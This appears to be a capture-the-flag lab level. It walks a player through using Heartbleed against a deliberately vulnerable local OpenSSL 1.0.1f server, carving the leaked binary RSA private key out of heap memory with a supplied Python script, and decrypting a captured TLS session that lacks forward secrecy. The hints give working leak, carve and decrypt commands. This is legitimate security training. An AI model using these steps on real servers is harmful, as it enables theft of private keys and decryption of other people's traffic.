# Level 4 (Bonus) — Carve the binary private key and decrypt a captured session

**Category:** attack · **Points:** 400 (bonus / extra credit) · **Target:** `vulnerable` (OpenSSL 1.0.1f, port 4433)

> **This is a bonus level.** You do **not** need it to complete the lab — the
> core levels (1–3 attack, 1–3 defense) stand on their own, and the
> "all core levels solved" banner fires without this one. It's the hardest
> attack: you carve a key out of **raw binary** heap memory and decrypt a packet
> capture. Attempt it for extra credit once the core path is done.

## Scenario
The crown jewel is the server's **TLS private key**. This time it isn't sitting
in memory as convenient text — it's there as **raw binary** (DER), the exact
bytes OpenSSL holds a key in, NUL bytes and all. No `BEGIN PRIVATE KEY` banner to
grep for; you have to recognise the key by its **structure** and carve it out of
the over-read yourself.

Why bother? Because someone kept a **packet capture** of a victim's encrypted
session to the server. That session used RSA key exchange — **no forward
secrecy** — so the very key you carve out decrypts the whole conversation after
the fact. The victim's secret is sitting in that capture, waiting for the key.

## Your objective
Leak the server's private key with Heartbleed, **carve the binary DER key** out
of the raw memory, download the published capture `flag4.pcap`, and **decrypt it
with the key** to read the victim's secret. The flag is inside the decrypted
session.

## What you're given
- `vulnerable` — OpenSSL 1.0.1f TLS server on `vulnerable:4433`. Its private key
  is resident in heap memory as binary DER (carve it out of the over-read), and
  at boot it recorded one victim session into `flag4.pcap`.
- `webapp` — the portal at <http://localhost:8090>; it serves the capture at
  <http://localhost:8090/flag4.pcap>. The capture is public — only the key
  decrypts the session inside.
- `attacker` — the Heartbleed client (`heartbleedExploit.py`), plus `python3`,
  `tshark`, and a `decrypt_capture.py` helper that turns the leaked key into the
  decrypted session. No host installs needed.

## Approach
> Assumes the lab is already up. If not, see [docs/how-to-run.md](../../docs/how-to-run.md).

1. **Leak raw memory to a file.** `heartbleedExploit.py ... --raw > leak.bin`.
   The key is in there as binary — it won't show up as readable text.
2. **Carve the key by its DER structure.** An RSA key in DER starts with the
   bytes `30 82 LL LL 02 01 00` (a SEQUENCE whose first element is `INTEGER 0`);
   the two `LL` bytes are its length, so you know exactly where it ends. Pull
   those bytes out and wrap them as a PEM file. (Hint 1 has a ready command.)
3. **Download the capture** of the victim's session from the portal.
4. **Decrypt the capture** with the carved key and read the victim's HTTP request
   — the flag is a query parameter in it. `tshark` is in the attacker image.

Stuck on the exact commands? Unfold the hints below.

## Hints
<details><summary>Hint 1 — leak and carve the binary key</summary>
Leak raw memory, then carve the DER key and wrap it as PEM. The carve is a few
lines of Python (in the attacker image); run it against the leak with your folder
mounted:
<pre>
# leak raw bytes to a file (re-run if the carve says "no key header")
docker compose run --rm -T attacker python3 heartbleedExploit.py vulnerable --raw > leak.bin

# carve the DER key out of the leak and write server.key (PEM)
docker compose run --rm -T -v "$PWD:/data" -w /data attacker python3 - leak.bin server.key &lt;&lt;'PY'
import base64, sys, textwrap
leak = open(sys.argv[1], 'rb').read()
i = 0
while True:
    j = leak.find(b'\x30\x82', i)
    if j &lt; 0:
        sys.exit('no DER key header in this leak — run the exploit again')
    if leak[j+4:j+7] == b'\x02\x01\x00':          # 30 82 LL LL 02 01 00
        n = leak[j+2] * 256 + leak[j+3]           # 2-byte DER length
        der = leak[j:j+4+n]
        b64 = '\n'.join(textwrap.wrap(base64.b64encode(der).decode(), 64))
        open(sys.argv[2], 'w').write(
            '-----BEGIN RSA PRIVATE KEY-----\n' + b64 + '\n-----END RSA PRIVATE KEY-----\n')
        print('carved', len(der), 'bytes ->', sys.argv[2])
        break
    i = j + 1
PY
</pre>
The key isn't in every over-read, so re-run the leak if the carve can't find it.
</details>
<details><summary>Hint 2 — why the key alone is enough</summary>The capture decrypts with the key <b>alone</b> because the session used RSA key exchange (cipher <code>TLS_RSA_WITH_AES_128_CBC_SHA</code>) — there is no forward secrecy to stop you.</details>
<details><summary>Hint 3 — download and decrypt</summary>Download the capture (<code>curl -s http://localhost:8090/flag4.pcap -o flag4.pcap</code>), then decrypt it with the carved key using the attacker image's helper. From the folder holding <code>flag4.pcap</code> and <code>server.key</code>: <code>docker compose run --rm -v "$PWD:/data" -w /data attacker python3 /app/decrypt_capture.py flag4.pcap server.key</code>. It prints the victim's HTTP request line. (The helper does the RSA step itself and then lets <code>tshark</code> decrypt from a key-log line: current <code>tshark</code>/GnuTLS refuses to decrypt straight from an RSA private key, so loading the key into Wireshark's <i>RSA keys list</i> no longer works either.)</details>
<details><summary>Hint 4 — where the flag is</summary>The victim's secret is in the decrypted HTTP request line, as a query parameter: <code>corp_secret=CTF_FLAG{...}</code>.</details>

## Submitting
```bash
./ctf.sh submit attack-04 'CTF_FLAG{...}'
```
